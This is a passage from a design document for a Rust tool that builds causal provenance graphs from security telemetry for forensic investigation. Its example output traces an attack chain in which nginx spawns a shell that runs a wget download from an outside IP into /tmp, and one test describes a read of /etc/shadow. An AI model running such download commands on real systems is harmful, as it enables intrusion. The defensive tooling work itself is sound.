# Aetia v0.1 Design — Provenance Substrate for Security Telemetry

Date: 2026-08-30
Status: Design frozen. `aetia-model`, `aetia-graph`, `aetia-query` and `aetia-cli`
are implemented and on `main`; the CADETS adapter, `aetia build` and the benchmark
harness remain. Section 11 lists what is deliberately deferred past v0.1.

## 1. Purpose and Scope

Aetia is a source-agnostic provenance substrate. It converts security telemetry
into a canonical provenance graph and exposes a stable API for causal
investigation. The deliverable is infrastructure, not a detector.

The v0.1 claim is narrow and testable:

> Given a supported telemetry source, Aetia produces a reproducible provenance
> graph, answers five causal queries over it with defensible, evidence-carrying
> results, and measures its own ingestion, storage, query, and retrieval
> behaviour through a first-class benchmark harness.

### In scope for v0.1

- Canonical provenance model (nodes, edges, events), independent of any source.
- DARPA TC E3 CADETS adapter.
- Immutable typed graph with bidirectional CSR adjacency and a versioned,
  memory-mappable on-disk snapshot format.
- Five queries: `why`, `ancestors`, `descendants`, `path`, `impact`.
- `aetia` CLI with text, JSON, and DOT output.
- `aetia-bench`: ingestion, storage, query, and evaluation measurement.
- Fixture-driven test suite; real CADETS E3 run as a documented manual gate.

### Explicitly out of scope for v0.1

Recorded in section 11 as post-v0.1 checkpoints. Nothing in that list may be
introduced during v0.1 implementation without a new design pass.

## 2. Foundational Decisions

These were settled during design and are frozen.

| Decision | Choice |
|---|---|
| Language | Rust |
| Graph representation | Aetia-owned immutable typed CSR + columnar attributes |
| Persistence | Aetia-owned versioned binary snapshot, memory-mappable |
| Construction | Separate mutable builder, one-way `freeze()` |
| Storage abstraction | None. `Graph` is the public abstraction; no `GraphStore` trait |
| Query interface | Five explicit functions. No query language |
| Time semantics | Timestamped edges + time-respecting traversal (no entity versioning) |
| Datasets | DARPA TC E3 CADETS only |
| Telemetry collection | None. Adapters over existing datasets only |
| Python bindings, UI | None |
| External dependencies | No database, no graph library, no async runtime |

Rationale for the two most consequential choices:

**Immutable CSR over an embedded KV store or graph database.** The workload is
"construct once, freeze, traverse enormously". CSR adjacency makes traversal a
contiguous memory walk; a KV store turns every hop into a lookup. A graph
database would additionally invert the dependency direction — Aetia's graph
semantics are the product, and must not be expressed in another system's model.

**Time-respecting traversal over entity versioning.** One node per entity keeps
node counts proportional to the trace, while a time filter on traversal removes
the false dependencies that make unversioned provenance useless (a long-lived
process otherwise makes everything an ancestor of everything). Versioned entity
nodes are the research-exact answer and remain available as a later builder
option; they are not needed to make v0.1 defensible.

## 3. Workspace Architecture

```
aetia/
├── crates/
│   ├── aetia-model    # canonical types only; zero internal dependencies
│   ├── aetia-graph    # GraphBuilder -> freeze -> Graph, snapshot, indexes
│   ├── aetia-query    # why / ancestors / descendants / path / impact
│   ├── aetia-cadets   # DARPA TC E3 CADETS adapter
│   ├── aetia-bench    # measurement + evaluation harness
│   └── aetia-cli      # `aetia` binary
├── fixtures/          # hand-written traces + expected outputs
├── bench/baselines/   # committed benchmark baselines
├── docs/
└── scripts/
```

Dependency directions:

```
aetia-cli
 ├── aetia-bench
 │    ├── aetia-query ──▶ aetia-graph ──▶ aetia-model
 │    ├── aetia-graph
 │    └── aetia-cadets ─────────────────▶ aetia-model
 ├── aetia-query
 └── aetia-cadets
```

`aetia-bench` depends directly on the public APIs of every layer it measures.
That is not leakage; separating ingestion, construction, serialization, load,
query, and evaluation cost is precisely its job.

### Enforced boundaries

1. **`aetia-cadets` depends on `aetia-model` only.** It cannot name `Graph`,
   `GraphBuilder`, or any query type. A CADETS-specific concept therefore
   cannot reach the graph layer: it is a compile error, not a review habit.
2. **`aetia-query` uses `aetia-graph`'s public API only.** If a query needs an
   internal CSR array, a meaningful accessor must be added to `Graph`. This
   check continuously validates the "stable query API" claim.
3. **Public API rule.** Only items explicitly exported and documented as public
   API are visible across crate boundaries. CSR arrays, indexes, serialization
   internals, and construction machinery stay private.
4. **`aetia-model` holds data contracts only.** It must never accumulate
   adapter errors (`CadetsError`), builder configuration, or CLI concerns.

### Dependency policy

`serde` / `serde_json` (interchange and fixtures), `memmap2` (snapshots),
`bytemuck` (safe zero-copy slice casts), `clap` (CLI), `thiserror` (errors),
`crc32fast` (snapshot integrity), `proptest` (dev). `rayon` is **not** part of
the architecture: the ingestion pipeline is written sequentially correct first,
and parallelism is introduced only where `aetia-bench` demonstrates it matters.

No graph library, no database, no async runtime.

## 4. Canonical Model (`aetia-model`)

### Identity and time

- `EntityId(u128)` — the source's own identifier (CADETS object UUIDs).
- `NodeId(u32)` — dense index assigned at build time, in first-seen order.
- `Timestamp(i64)` — nanoseconds since the Unix epoch. Monotonicity of the
  input is not assumed; ordering is established during `freeze()`.

### Node kinds (closed enum)

| Kind | Identity | Typed attributes |
|---|---|---|
| `Process` | subject UUID | pid, ppid, cmdline, exe path, start ts |
| `File` | file object UUID | path (may be absent) |
| `NetworkEndpoint` | netflow UUID | local/remote address and port |
| `Pipe` | pipe UUID | — |
| `User` | principal UUID | uid, username |

The enum is closed deliberately. Source record types that do not map are
**dropped and counted**, never silently absorbed. `IngestReport` carries
per-kind `seen` / `mapped` / `dropped` / `malformed` counts. Unexplained gaps
in a provenance graph are worse than absent features, so drop accounting is
treated as a correctness property.

### File identity

Node identity is the **object UUID**, not the filesystem path. CADETS assigns a
new UUID when a path is re-created, and one UUID may carry several paths. Path
is therefore an **index with a many-to-many relationship** to nodes. A query
naming a path resolves to a set of nodes and explains all of them, reporting
how many matched. Collapsing them into a single node would be convenient and
false.

### Edge kinds — direction is causal influence

`src` influenced `dst`. `ancestors` walks incoming edges, `descendants` walks
outgoing edges. This invariant is tested and non-negotiable.

| Edge | Direction | Meaning |
|---|---|---|
| `Exec` | File → Process | image determines what the process becomes |
| `Spawn` | Process → Process | parent to child |
| `Write` | Process → File | process content into file |
| `Read` | File → Process | file content into process |
| `Create` | Process → File | existence change |
| `Delete` | Process → File | existence change |
| `Connect` | Process → NetworkEndpoint | outbound association |
| `Accept` | NetworkEndpoint → Process | inbound association |
| `Send` | Process → NetworkEndpoint | outbound data |
| `Recv` | NetworkEndpoint → Process | inbound data |
| `Mmap` | File → Process | mapped content |
| `RunsAs` | User → Process | authority |
| `PipeWrite` | Process → Pipe | process content into pipe |
| `PipeRead` | Pipe → Process | pipe content into process |

Pipe-mediated flow is representable: a process writing to a pipe is a
`PipeWrite`, a process reading from one is a `PipeRead`. There is deliberately
no `PipeCreate` — pipe creation carries no causal information the fork edge
does not already supply, so a pipe-create event is an accounted gap and a
candidate severance rather than an edge.

The motivating scenario resolves under these rules without special cases:
`NetworkEndpoint -Recv-> nginx -Spawn-> sh -Spawn-> wget -Write-> /tmp/vUgefal`.
`why(/tmp/vUgefal)` walks incoming edges and terminates at the network
endpoint, which has no time-valid incoming edge. Root discovery is structural,
never a hardcoded list of "interesting" node types.

### Event

```rust
pub struct Event {
    pub ts: Timestamp,
    pub kind: EdgeKind,
    pub src: EntityRef,      // EntityId + NodeKind + attributes if first seen
    pub dst: EntityRef,
    pub source_offset: u64,  // record ordinal within the origin file
}
```

`source_offset` is the provenance of the provenance. It is the record's
ordinal (the Nth record in the file), not a byte offset: Avro records are
variable-length and the container reader does not expose byte positions. It yields an unbroken
chain: query result → causal edge → canonical event → original telemetry
record. It is mandatory on every edge and must not be compromised for space.

There is **no generic attribute map**. A `HashMap<String, Value>` would be the
back door through which source-specific fields reach queries, defeating the
model boundary. A new field requires an explicit field and a deliberate
decision.

### Source contract

```rust
pub trait Source {
    type Events<'a>: Iterator<Item = Result<Event, SourceError>> where Self: 'a;
    fn name(&self) -> &'static str;
    fn events(&mut self) -> Self::Events<'_>;
}
```

A generic associated type keeps dispatch static and avoids `Box<dyn Iterator>`
inside the model crate. The CLI selects the concrete adapter from `--source`.

`SourceError` carries only source-agnostic shapes: `Io`,
`Malformed { offset, reason }`, `UnsupportedRecord { kind }`.

## 5. Ingestion, Construction, and Storage (`aetia-graph`)

```
Source ──streaming──▶ GraphBuilder ──freeze()──▶ Graph ──▶ snapshot ──mmap──▶ queries
```

### Stage 1 — Ingest (streaming)

The `Source` iterator feeds `GraphBuilder::push(Event)` one event at a time.
The source file is never loaded whole; memory grows only with the graph. A
malformed record is counted and skipped; `--strict` promotes it to a fatal
error for CI use.

### Stage 2 — Build (mutable, construction-optimized)

```
GraphBuilder
├── ids:     HashMap<EntityId, NodeId>   // interning, first-seen wins
├── nodes:   Vec<NodeRecord>             // kind + attributes
├── edges:   Vec<EdgeRecord>             // flat, unsorted, append-only
└── strings: StringInterner              // paths, cmdlines, usernames
```

No adjacency is maintained during construction. CSR is excellent for traversal
and unusable for mutation; the two-phase split exists so neither structure has
to compromise.

An edge referencing an unseen entity creates that node immediately with unknown
attributes. Later events fill them in: first-seen non-empty value wins, and
conflicting values are counted in the report.

**Determinism of identifier assignment.** `NodeId` and `StringId` are assigned
in first-seen input order. Serialization walks the interner's stable vector,
never a hash map's iteration order. Violating this silently destroys snapshot
reproducibility, so it is stated as an invariant and property-tested.

### Stage 3 — Freeze

`freeze()` is the one-way transition from construction to query
representation.

1. Compute `permutation_out`, a deterministic ordering of edge indices by
   `(src, ts, dst, kind)`; build `out_offsets[node_count + 1]` and
   `out_edges[]`.
2. Compute `permutation_in`, ordered by `(dst, ts, src, kind)`; build
   `in_offsets[]` and `in_edges[]`.
3. Both adjacency lists are therefore **sorted by timestamp within each node**,
   which makes the time bound in section 6 a binary search rather than a
   neighbour scan. This is the reason the time model is affordable.
4. Node attributes become columnar arrays (`kind[]`, `ts[]`, `path_ref[]`,
   `pid[]`, and so on).
5. Indexes are built: `path → [NodeId]` (many-to-many), `pid → [NodeId]`,
   `EntityId → NodeId`.

**The edge table is stored once.** CSR arrays hold edge indices into it; edge
records are never physically duplicated or re-sorted into a second copy. The
canonical edge columns are `edge_src[]`, `edge_dst[]`, `edge_kind[]`,
`edge_ts[]`, `edge_offset[]`.

`edge_src` and `edge_dst` are retained even though CSR position implies the
source node. They make `get_edge(id)` O(1), keep the edge table
self-describing, and make validation, debugging, and future indexes far
simpler. Storage is not the binding constraint.

**Freeze invariant.** After `freeze()` succeeds, the resulting `Graph` is
immutable: all identifiers, indexes, adjacency lists, and serialized
representations are stable for the lifetime of that graph. `GraphBuilder` is
**not queryable** — the builder builds, the frozen graph answers questions. Two
semantic implementations of the same query must never exist.

**Reproducibility.** All sort keys are total and all identifier assignment is
input-ordered, therefore identical input bytes produce a byte-identical
snapshot. Reproducibility is verified by hash comparison, not by inspection.

### Duplicate edges

Repeated telemetry (a `Read` fired forty thousand times on one descriptor)
produces forty thousand edges. They are **kept, not merged**, and their ratio
is reported. That volume is the honest baseline any future reduction technique
must beat; merging it away in v0.1 would erase the very measurement the project
exists to produce.

### Stage 4 — Snapshot

```
Header:
  magic          "AETIA\x00\x00\x00"   (8 bytes, fixed; carries no version)
  format_version u32
  flags          u32
  node_count     u64
  edge_count     u64
  section_count  u32

Section table (one entry per section):
  id, offset u64, len u64, elem_count u64, crc32 u32

Sections (each 64-byte aligned):
  node_kind, node_ts, node_path_ref, node_pid, ...
  edge_src, edge_dst, edge_kind, edge_ts, edge_offset
  out_offsets, out_edges, in_offsets, in_edges
  string_blob, string_table
  ingest_report            (typed binary, see below)
```

- Little-endian only; other byte orders are rejected explicitly.
- `format_version` mismatch is a hard error. No migrations in v0.1.
- Header and section table (including their CRCs) are validated on every open,
  which is O(1). Full per-section CRC verification runs only under
  `aetia inspect --verify`; hashing gigabytes on every query would destroy the
  fast-open property that motivates the snapshot.
- Loading is `mmap` plus header validation plus zero-copy slice casts via
  `bytemuck`. Opening is O(1) plus page faults; queries re-parse nothing.

**`IngestReport` is a typed binary section, not JSON.** Text serialization
inside the snapshot would put key ordering, escaping, and whitespace on the
critical path of byte-identical reproducibility. Fields: source name, adapter
version, events seen/mapped/dropped/malformed, per-kind counts, attribute
conflicts, duplicate-edge ratio. JSON remains an export and display format via
`aetia inspect --format json`.

The report contains **no wall-clock build time and no host identity**. Either
would make the snapshot differ between two runs over identical input and break
the byte-identical guarantee. Build timing belongs to `aetia-bench` output, not
to the artifact.

The report travels **inside** the snapshot. A graph that cannot explain its own
construction has no standing to explain anything else.

### Storage envelope

For roughly 30M edges: edge columns approximately 0.75–1.0 GB (`src` u32
~120 MB, `dst` u32 ~120 MB, `kind` u8 ~30 MB, `ts` i64 ~240 MB, `offset` u64
~240 MB); bidirectional CSR adds roughly 240 MB of edge indices (120 MB per
direction) plus about 8 bytes per node of offsets. With nodes, strings, and
indexes, the expected snapshot is in the 1.5–2+ GB range and is memory-mapped
rather than loaded.

These are envelope figures for planning only. The authoritative numbers come
from `aetia-bench`, not from architectural estimation.

### Layout privacy

The mapped layout is never public. Consumers see `graph.node(id)`,
`graph.edge(id)`, `graph.outgoing(...)`, `graph.incoming(...)` — never
`out_offsets()` or raw byte accessors. The physical format is an implementation
detail; the provenance and query semantics are the product.

## 6. Query Engine (`aetia-query`)

### The public graph contract

```rust
impl Graph {
    fn node(&self, id: NodeId) -> NodeView<'_>;
    fn edge(&self, id: EdgeId) -> EdgeView<'_>;
    fn incoming(&self, id: NodeId, at_or_before: Timestamp) -> impl Iterator<Item = EdgeView<'_>>;
    fn outgoing(&self, id: NodeId, at_or_after: Timestamp) -> impl Iterator<Item = EdgeView<'_>>;
    fn nodes_by_path(&self, path: &str) -> &[NodeId];
    fn nodes_by_pid(&self, pid: u32) -> &[NodeId];
    fn node_by_entity(&self, id: EntityId) -> Option<NodeId>;
    fn counts(&self) -> Counts;
    fn report(&self) -> &IngestReport;
}
```

The time bound is a **parameter of the accessor**, not a filter applied after
enumeration. It resolves to a binary search over the timestamp-sorted adjacency
built in section 5, and that fact stays behind the API.

### Time-respecting backward traversal

```
frontier ← {(target, T)}
best[n]  ← latest t_max at which n has been reached
while frontier not empty:
    (n, t_max) ← pop
    for e in graph.incoming(n, t_max):        // binary search, no scan
        if e.ts > best[e.src]:                // relaxation, not a visited set
            best[e.src] ← e.ts
            record edge
            push (e.src, e.ts)
```

A plain visited set would be incorrect: a node reached later has a wider
admissible time window and must be re-expanded. Termination follows from
`best[]` increasing monotonically per node over a finite set of timestamps.
`descendants` is the exact mirror over `outgoing` with the inequality reversed.

### `why(n, T)`

1. Time-respecting backward closure from the target at time `T`.
2. Classify terminals: **true roots** (no time-valid incoming edge) versus
   **truncated frontier** (a budget was reached).
3. Emit both, labeled distinctly, with `complete: bool`.

A third terminal category, `severed_at`, holds nodes the walk stopped on whose
edges in the direction of travel were dropped at ingest. It is disjoint from
`roots` and `truncated_at` by construction, and a node in it is never reported
as a root: the explanation stops there because data is missing, not because
nothing came before.
Severance marking does not depend on record order: a drop whose attribution
arrives before its node's first event is deferred and applied when the graph is
frozen. `unattributable_drops` counts only attributions naming entities no
mapped edge ever named, so the severance could not be placed on a node.

`complete` is false when a budget truncated the walk or when `severed_at` is
non-empty. The rule is frontier-only: a drop on a node the walk passed
*through* does not affect `complete`, because the explanation did not stop
there and so nothing is missing from it. On a real trace unmapped events are
everywhere, and a rule that flipped `complete` for any drop touching any node
in the answer would make every answer incomplete and the flag worthless.
`complete: false` means "this answer stops somewhere it should not", never
"this file had drops".

`severed_at` is computed whether or not the query labels roots: `ancestors` and
`descendants` do not classify, but their `complete` must be honest too.

**Known limitation: one gap class still attributes severance.** Severance is
attributed only for event types the adapter models as influence, so a dropped
bookkeeping event marks nothing. The discriminator is the event TYPE, not the
(type, object kind) combination, and one combination therefore over-attributes:
`EVENT_CREATE_OBJECT` on a `Pipe`. It loses nothing by this design's own
argument — the fork edge already carries the link between processes sharing a
pipe, which is why there is no `PipeCreate` — yet its type is directional,
because the same type maps to `Create` on a `File`. It is parked rather than
fixed, for three reasons. The blast radius is small and the frontier-only rule
absorbs most of it: a process that created a pipe almost always has outbound
edges, and a pipe with a real `PipeWrite` has an inbound one, so neither is
usually a terminal — unlike `EVENT_OPEN`, which touches nearly every entity on
E3. Narrowing it would require a hand-maintained table of excluded
(type, kind) combinations, and this project has been bitten three times by
exactly that kind of drift (section 4's direction table against its executable
test, the adapter's `EXPECTED` table against `edge_for`, and `sides` against
`edge_for`); trading a small over-attribution for a new drift surface is the
wrong trade today. And the error is in the safe direction: it can only make an
answer look less complete than it is, never more. A later reader is welcome to
overrule this with the per-combination table, knowing the cost.

**Known limitation: severance carries no timestamp.** A drop is a property of a
node, not of a point in time, so a record dropped at `ts 9000` makes
`why(target, at=100)` incomplete even though the edge it lost could never have
been admitted at that observation time. The error is one-sided — an answer is
never falsely complete, only pessimistically incomplete — so it is not a
correctness break, but it is the time-respecting standard the rest of the
engine holds to, not yet applied to completeness. Carrying a timestamp per
attribution and filtering severance by the observation time is post-v0.1 and
deliberately not attempted here.

**Honest statement of where the reduction comes from.** Under an exact closure
every reached node already lies on a root-to-target path, so a "prune to
root-anchored paths" step is degenerate. It has effect only under budget
truncation or edge-kind filtering. The reduction in result size in v0.1 comes
from the **time filter**, not from pruning. Any claim otherwise would be
contradicted by the benchmark.

### `path(a, b, start_at)`

```
Goal:        one fewest-hop path from a to b
Constraint:  edge timestamps non-decreasing along the path; first edge ts >= start_at
Selection:   among equal-hop valid paths, a deterministic total tie-break
Output:      nodes, edges, hop count, start_ts, end_ts, complete
v0.1:        no path count, no k-path enumeration
```

`start_at` is **required**. `path` has two endpoints and no natural observation
time, and inferring `now()` would be meaningless over a recorded trace.

**Known limitation: `path` has no completeness concept.** "No path from X to Y"
is a confident negative, and it is the answer a dropped record most easily
falsifies, yet `path` carries no `complete` flag, honours no
`--fail-on-truncated`, and says nothing about severance along the route it
searched. The omission is deliberate in v0.1 and is not yet addressed:
extending the flag means first deciding what a severed negative asserts —
whether a route the data cannot show is reported as "no path" or as "unknown" —
and that decision belongs with the work, not ahead of it. Until then a `path`
negative must be read as "no route in this graph", never as "no route
happened".

The traversal state is `(node, arrival_time)`, not `node`. Given
`A -10:00-> X`, `A -10:10-> X`, `X -10:05-> B`, marking `X` visited on the
10:10 arrival would incorrectly declare `B` unreachable. The search is
level-synchronous by hop count, retaining for each node the earliest arrival
time achieved so far and re-expanding a node when a strictly earlier arrival is
found. Earliest arrival dominates: it admits a superset of subsequent edges.

**No path count in v0.1.** With duplicate telemetry edges preserved, "distinct
path" has at least three defensible definitions (per `EdgeId`, per
`(src, dst, kind)`, per `(src, dst, kind, ts)`), one of which would import
display semantics into the query layer. Counting is deferred until workloads
justify a documented definition.

### Result types

Closure queries return `Subgraph`; `path` returns `Path`. They are different
concepts and are not forced into one container for superficial uniformity.

```rust
pub struct Subgraph {
    nodes: Vec<NodeId>,             // sorted, deterministic
    edges: Vec<EdgeId>,             // sorted, deterministic
    target: NodeId,
    roots: Vec<NodeId>,
    truncated_at: Vec<NodeId>,
    severed_at: Vec<NodeId>,
    truncation_reason: Option<TruncationReason>,  // MaxNodes | MaxEdges | MaxDepth
    complete: bool,
    stats: QueryStats,              // nodes visited, edges examined, depth, elapsed
}

pub struct Path {
    nodes: Vec<NodeId>,
    edges: Vec<EdgeId>,
    start_ts: Timestamp,
    end_ts: Timestamp,
    stats: QueryStats,
}
```

`stats.elapsed` exists for the benchmark harness and never enters comparison,
output hashing, or machine-readable results.

### The five queries

| Query | Definition |
|---|---|
| `ancestors(n, T)` | backward closure, terminals unlabeled |
| `descendants(n, T)` | forward closure, mirror algorithm |
| `why(n, T)` | backward closure plus terminal classification |
| `impact(n, T)` | forward closure plus terminal classification |
| `path(a, b, start_at)` | one fewest-hop time-respecting path |

`why` and `impact` are thin labeling layers over the two closures. There is one
traversal implementation, mirrored — not five algorithms.

### Budgets

`max_nodes`, `max_edges`, `max_depth`. All deterministic. A node budget alone
does not protect against a two-node subgraph carrying forty thousand edges,
hence the separate edge budget. **No wall-clock budget**: a query whose result
depends on machine load is not reproducible.

### Default observation time

`T` defaults to the target node's **last observed activity** and is always
echoed in output. It is never silently `now()`.

## 7. Command-Line Interface (`aetia-cli`)

```
aetia build       <input> --source cadets -o trace.aetia [--strict] [--limit N] [--schema FILE]
aetia inspect     trace.aetia [--verify] [--format text|json]
aetia why         trace.aetia <selector> [--at TS]    [budgets] [--format ...]
aetia ancestors   trace.aetia <selector> [--at TS]    [budgets] [--format ...]
aetia descendants trace.aetia <selector> [--after TS] [budgets] [--format ...]
aetia impact      trace.aetia <selector> [--after TS] [budgets] [--format ...]
aetia path        trace.aetia <from-selector> <to-selector> --after TS [--format ...]
aetia bench       <build|all> --out results.json [--scale N] [--seed N] [--iterations N] [--quick]
```

`--limit N` on `build` bounds both passes to the first N source records
(counting malformed ones), for fast iteration over a large trace. Both passes
read the same prefix, so the entity set is bounded too: an event in that prefix
whose subject or object is defined later in the file is counted as "never
defined", which a bounded run expects and which is not evidence of damage. It is
recorded in the `IngestReport`, so a truncated build can never be mistaken for
a full one.

`--schema FILE` on `build` supplies the Avro schema for a raw datum stream (no
container header). A container file carries its own schema, so the flag is
unneeded for one; a raw stream without it is rejected.

`--quick` on `bench` runs a reduced iteration count and fixture-scale inputs
only; it is the form CI executes.

### Selector grammar

```
Selector:
    path:<filesystem-path>
    pid:<pid>
    uuid:<entity-id>
    node:<node-id>
```

A bare argument is interpreted as `path:`. Documentation refers to this as the
**selector grammar**, and reserves the bare word "path" for the `path` graph
query. `path:` the selector scheme and `path(a, b)` the temporal query are
unrelated concepts and must not be described with shared vocabulary.

Per section 4, a `path:` selector may resolve to several nodes. The default is
to **explain all of them**, segmented per node with its UUID and first/last
activity, preceded by a line stating how many matched. `--node <NodeId>`
selects one, and **must belong to the selector's resolution set**; a `--node`
outside that set is rejected rather than silently overriding the selector.

### Output formats

`--format text|json|dot` is the canonical option on every query command, and on
`inspect` (`text|json`). There is no separate `--json` flag with different
semantics.

**`text`** — human tree with evidence on every edge:

```
why path:/tmp/vUgefal   (1 match: 4b1e…c07, at 2018-04-06T11:32:18.442Z)

NetworkEndpoint 81.49.200.166:80                       [root]
└─ Recv    11:29:57.201  rec#18_402_119
   Process 4721  nginx  /usr/local/sbin/nginx
   └─ Spawn 11:31:04.883  rec#18_419_006
      Process 4988  sh  /bin/sh -c …
      └─ Spawn 11:31:05.019  rec#18_419_112
         Process 4991  wget  wget http://81.49.200.166/vUgefal
         └─ Write ×3  11:32:18.401→11:32:18.442  rec#18_429_372 (+2)
            File /tmp/vUgefal                          [target]

complete: true   roots: 1   truncated: 0   severed: 0   nodes: 5   edges: 6 (4 shown, 2 collapsed)
```

Terminal classification is visible in output: `[root]`,
`[truncated frontier]`, `[severed frontier]`, `[target]`. Reporting a truncated
frontier as a root would misrepresent an incomplete answer as a complete one.

Roles are not exclusive, and the labels are joined with `+` when a node holds
more than one: a `why` on a node whose only ancestry was dropped makes the
target itself the severed frontier, and printing `[target]` alone would delete
the only marker explaining `complete: false`. A severed frontier also carries
its drop reason beside the label, in text and in DOT, so the operator reading
`Reading the drop breakdown` in Appendix A can tell an expected gap from
damage without re-running the query as JSON.

**`json`** — the integration API, with its own `schema_version` that is
independent of the internal Rust structures, so internals can change without
breaking consumers:

```json
{
  "schema_version": 1,
  "query":  { "kind": "why", "target": "...", "at": "..." },
  "graph":  { "source": "...", "format_version": 1, "node_count": 0, "edge_count": 0 },
  "result": { "complete": true, "truncation_reason": null },
  "nodes":  [],
  "edges":  [],
  "roots":  [],
  "truncated_at": [],
  "severed_at": [],
  "severed": []
}
```

Arrays are sorted; no timings are present. Output is byte-stable across runs
and diffable in tests.

**`dot`** — Graphviz, for visual inspection. No stability guarantee.

### Parallel-edge collapse is display-only

Forty thousand `Read` edges render as one edge with a count, first and last
timestamps, and a representative `source_offset`. The graph, the query result,
and every metric see all forty thousand. No display optimization may propagate
backward into query semantics.

### Timings

`--stats` writes timing to stderr. Machine-readable output never contains it.

### Exit codes (public contract)

| Code | Meaning |
|---|---|
| 0 | success (including an incomplete result, when `--fail-on-truncated` is absent) |
| 1 | operational or internal error |
| 2 | selector matched nothing |
| 3 | result incomplete — budget truncated or a severed frontier; emitted only with `--fail-on-truncated` |

This distinguishes "the query worked and found nothing", "the query worked but
was incomplete" (a budget truncated it, or a frontier was severed by records the
adapter could not use), and "the query failed".

## 8. Test Strategy

Development is test-first: fixture and failing test before implementation.

### Fixtures

`fixtures/<scenario>/` contains `source.json` (CADETS-shaped records, hand
written, tens of lines), `expected/*.json` (byte-exact CLI output), and
`meta.toml`. Each fixture pins one claim.

| Fixture | Pins |
|---|---|
| `wget-drop` | end-to-end motivating scenario; `why` returns exactly the five-node chain |
| `false-dependency` | process writes F at t1, reads `/etc/shadow` at t2 > t1; `why(F)` must not contain shadow |
| `recreated-path` | one filesystem path, two File UUIDs; both explained, segmented |
| `read-storm` | 40k `Read` edges; display collapse correct, `--max-edges` truncates with reason, metrics see all 40k |
| `cycle` | mutual influence P→F→P; traversal terminates without duplicate nodes |
| `malformed` | drop and malformed accounting exact; `--strict` fails, default does not |
| `multi-root` | two independent entry points; both classified as roots, neither dropped |
| `severed-frontier` | a severed frontier is reported as such and never as a root; `complete` is false; an interior drop leaves it true |
| `pipe-flow` | pipe-mediated flow reaches the writer through the pipe node, with both pipe edge directions and the time filter respected |

`false-dependency` is the decisive test. It fails under a time-blind traversal.
If it ever passes without the time filter, the time model — and the design's
central correctness claim — is broken.

`severed-frontier` is its counterpart for the second correctness claim: it
fails under a severance-blind traversal. If it ever passes with
`complete: true`, drop accounting has stopped reaching the answer. It severs on
a DAMAGE-class drop — a write into the pipe whose subject no record in the file
defines — because only a drop that lost a real edge can prove anything here: a
GAP-class drop loses none and is deliberately not attributed. Its `why` output
is pinned by golden in text, JSON and DOT, so the severed role, the drop reason
beside it and the severed count cannot quietly stop being rendered.

### Layers

1. **Unit tests** per crate.
2. **Golden CLI tests** — byte-exact JSON comparison, enabled by keeping
   timings on stderr.
3. **Property tests** (`proptest`) over generated event streams:
   - building twice from identical bytes yields an identical snapshot hash;
   - snapshot roundtrip is indistinguishable through the public `Graph` API;
   - every edge in any result exists in the graph with matching `src` / `dst`;
   - along every root-to-target path in a `why` result, timestamps are
     non-decreasing toward the target;
   - `n ∈ ancestors(m)` if and only if `m ∈ descendants(n)` under mirrored time
     bounds.

## 9. Benchmark and Evaluation Harness (`aetia-bench`)

```
aetia bench <build|all> --out results.json
                                     [--scale N] [--seed N] [--iterations N] [--quick]
```

There is no config file. An earlier draft specified `--config bench.toml`,
which is not implementable: the workspace has no TOML parser and adding one
breaks the no-new-dependency rule. The configuration is three integers, so it
is three flags. `--quick` sets a small scale and iteration count in one word
and is what CI runs.

`ingest` and `query` are not values of the positional. Building the graph is
the ingest, and its phases are already rows in `stage_us`; the query benchmark
cannot run without a graph. Those two words would each have named one existing
mode. `build` measures ingest and graph statistics; `all` adds the query
benchmark, which at large scale is the slow part and can be skipped.

### Measurement paths

**Ingestion and construction** — events per second, MB/s, wall time per stage
(`open_and_index`, `decode_and_push`, `freeze`, `serialize`; parse is not separately
measurable because the adapter decodes lazily inside the push loop), peak RSS via a thin platform shim
(`GetProcessMemoryInfo` on Windows, `/proc/self/status` on Linux).

**Graph statistics** — counts per node and edge kind, degree distribution
percentiles, duplicate-edge ratio, and snapshot size **per section**, so
storage cost is attributed rather than estimated.

**Query** — a fixed query set over N iterations: p50/p95/p99 latency, plus
the three deterministic counters `QueryStats` reports — `frontier_pops`
(expansions performed, the work metric), `edges_examined`, and
`nodes_in_result` (the size of the answer). All three are deterministic and
gated; latency is machine-dependent and is reported only. An earlier draft of
this section said "nodes-visited", which maps to neither field: a
time-respecting traversal re-expands a node once per improving bound, so
expansions and answer size are different numbers.

**Evaluation** — specified, not implemented; see the next subsection.

### Workload

Benchmarks run on a seeded synthetic CDM trace from `aetia-fixtures`:
`synthetic_trace(dir, scale, seed)`. `scale` is the event count, and entity
counts derive from it at fixed ratios — one process per hundred events, one
file per twenty — so the graph's shape is constant as scale grows and figures
at different scales stay comparable. Entity selection is power-law skewed,
because real telemetry is heavy-tailed; the skew is asserted as a property of
the generated trace rather than assumed.

**The workload now has locality, and its parameters are chosen, not measured
from real telemetry.** Each process has a skewed activity window and a skewed
file working set. A child's window opens inside its parent's and the `Spawn`
edge carries the child's start, so ancestry is time-respecting by construction;
an event takes its timestamp from inside its process's window, so timestamps
are no longer monotonic in record order (the CSR sorts adjacency by timestamp,
and no deterministic metric depends on emission order). Event uuids are
therefore a plain counter, since timestamps are no longer unique. Working sets
are drawn from a *neighbourhood* of the file range, not from the whole of it:
each process gets a home offset and picks from a window of `W = 16` files, with
the skew applied inside the neighbourhood so each one has its own small hub.
`W` is an absolute constant rather than a fraction of the file count, so the
local structure stays fixed while the graph grows. `P·W/F` is 3.2, but that
counts processes whose neighbourhood *covers* a file, not processes that
*touch* it, and it overcounts: working-set sizes are skewed and deduped, the
pick inside a neighbourhood is skewed again, and only about 61% of declared
files are touched at all. Measured distinct process-to-file pairs per touched
file are 1.80 at 2,000 events, 1.78 at 5,000, 1.58 at 20,000 and 1.58 at
100,000: about half of 3.2, and drifting 12% across scale rather than
constant. The first attempt drew working sets
from the whole range with the global skew and was measured to fail: closure
fraction 86.6% at scale 5,000 and 90.3% at 50,000, rising with scale, because
the low-index files landed in nearly every working set and one shared hub
reconnected everything. Small sets drawn globally are sampling, not locality.
Degree skew alone was never the fix: skew shapes the marginal degree
distribution, while closure size is governed by *correlation* — who touches
whom, and when.

**The property is about system size, not trace length.** As the system grows,
a typical closure covers a smaller fraction of it. Measured as the median
closure fraction over about twelve sampled File nodes (every
`(files / 12)`-th in id order), `why` from each, between 2,000 and 20,000
events, at three seeds:

| seed | median fraction at 2k | at 20k | ratio | median closure at 20k |
|---|---|---|---|---|
| 5 | 0.3295 | 0.1738 | 0.527 | 146 |
| 7 | 0.6374 | 0.1779 | 0.279 | 145 |
| 42 | 0.3659 | 0.0857 | 0.234 | 70 |

The fall comes from the entity population growing with scale (one file per
twenty events), not from locality bounding closures as a trace lengthens. With
